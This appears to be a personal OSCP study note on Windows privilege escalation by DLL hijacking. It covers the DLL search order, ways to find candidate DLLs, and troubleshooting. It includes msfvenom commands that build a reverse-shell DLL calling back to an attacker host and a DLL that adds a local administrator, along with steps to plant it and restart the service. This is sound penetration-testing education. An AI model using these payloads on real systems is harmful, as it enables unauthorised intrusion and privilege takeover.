---
tags: [oscp, privesc, windows, dll-hijacking]
aliases: [DLL Hijacking, DLL Search Order]
---

# :LiPuzzle: DLL Hijacking

Back to [[00 - Service Misconfigs Index]]

A privileged program/service loads a DLL **by name** (not full path). Windows searches a fixed order of directories; if you can write a malicious DLL to a directory searched **before** the real one, your DLL loads with the program's privileges.

## :LiBrain: DLL search order (simplified)
1. The application's directory
2. `C:\Windows\System32`
3. `C:\Windows\System`
4. `C:\Windows`
5. Current working directory
6. Directories in `PATH`

> [!tip] The exploitable cases: a **missing DLL** the app looks for in a writable app dir, or a **writable directory early in `PATH`**.

## :LiSearch: Detect candidates

### With Process Monitor (procmon) — the reliable way
1. Run procmon (needs an interactive session; or do this on a lab clone of the app).
2. Filter: `Result is NAME NOT FOUND` **and** `Path ends with .dll`.
3. Restart the target service/app; note DLLs it fails to find in a **writable** location.

### Without procmon — check writable dirs in PATH
```cmd
echo %PATH%

:: test each dir for write access
accesschk.exe /accepteula -dqv "C:\some\pathdir"

icacls "C:\some\pathdir"
```
PowerUp:
```powershell
:: writable %PATH% dirs
Find-PathDLLHijack

:: pair with services that load DLLs
Get-ModifiableService
```

## :LiListOrdered: Exploit

### 1. Generate a malicious DLL (match the DLL name the app wants)
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=443 -f dll -o hijackme.dll

:: or add-admin:
msfvenom -p windows/x64/exec CMD="net localgroup administrators user /add" -f dll -o hijackme.dll
```

### 2. Place it as the missing DLL name in the writable, earlier-searched dir
```cmd
copy hijackme.dll "C:\App\Dir\MISSINGNAME.dll"
```

### 3. Trigger the load (restart service / relaunch app / reboot)
```cmd
sc stop <service> & sc start <service>
```
Catch your shell / use the admin.

> [!note] Custom DLL route: if you need the app to keep working, write a **proxy DLL** that forwards exports to the real DLL and runs your payload in `DllMain`. For OSCP, a plain payload DLL that pops a shell is usually enough.

## :LiTriangleAlert: Common errors & fixes

> [!bug] DLL ignored / `The specified module could not be found`
> - **Architecture mismatch** — a 32-bit process won't load a 64-bit DLL. Match arch to the target process (`tasklist`/procexp).
> - Wrong DLL name or wrong directory (not actually earlier in search order). Re-check procmon path.

> [!bug] App crashes instead of running payload
> Your DLL is missing exports the app needs. Use a **proxy/forwarder DLL**, or pick a different hijack where the DLL is optional.

> [!bug] No procmon / no GUI
> You can't easily observe `NAME NOT FOUND`. Fall back to **writable PATH dir** hijacks (PowerUp `Find-PathDLLHijack`) or skip DLL hijacking for an easier technique.

> [!bug] Can't restart the service to trigger
> Reboot (if permitted) for auto-start services, or find a user action that reloads the DLL.

## :LiRefreshCw: When to skip
DLL hijacking is the fiddliest service misconfig. On the exam, exhaust [[Weak Service Permissions]], [[Unquoted Service Path]], [[AlwaysInstallElevated]], and [[03 - Token Privileges Overview|token privileges]] first.

## :LiLibrary: References
- msfvenom: `https://www.offsec.com/metasploit-unleashed/msfvenom/`
- Process Monitor: `https://learn.microsoft.com/sysinternals/downloads/procmon`
- PowerUp: `https://github.com/PowerShellMafia/PowerSploit`
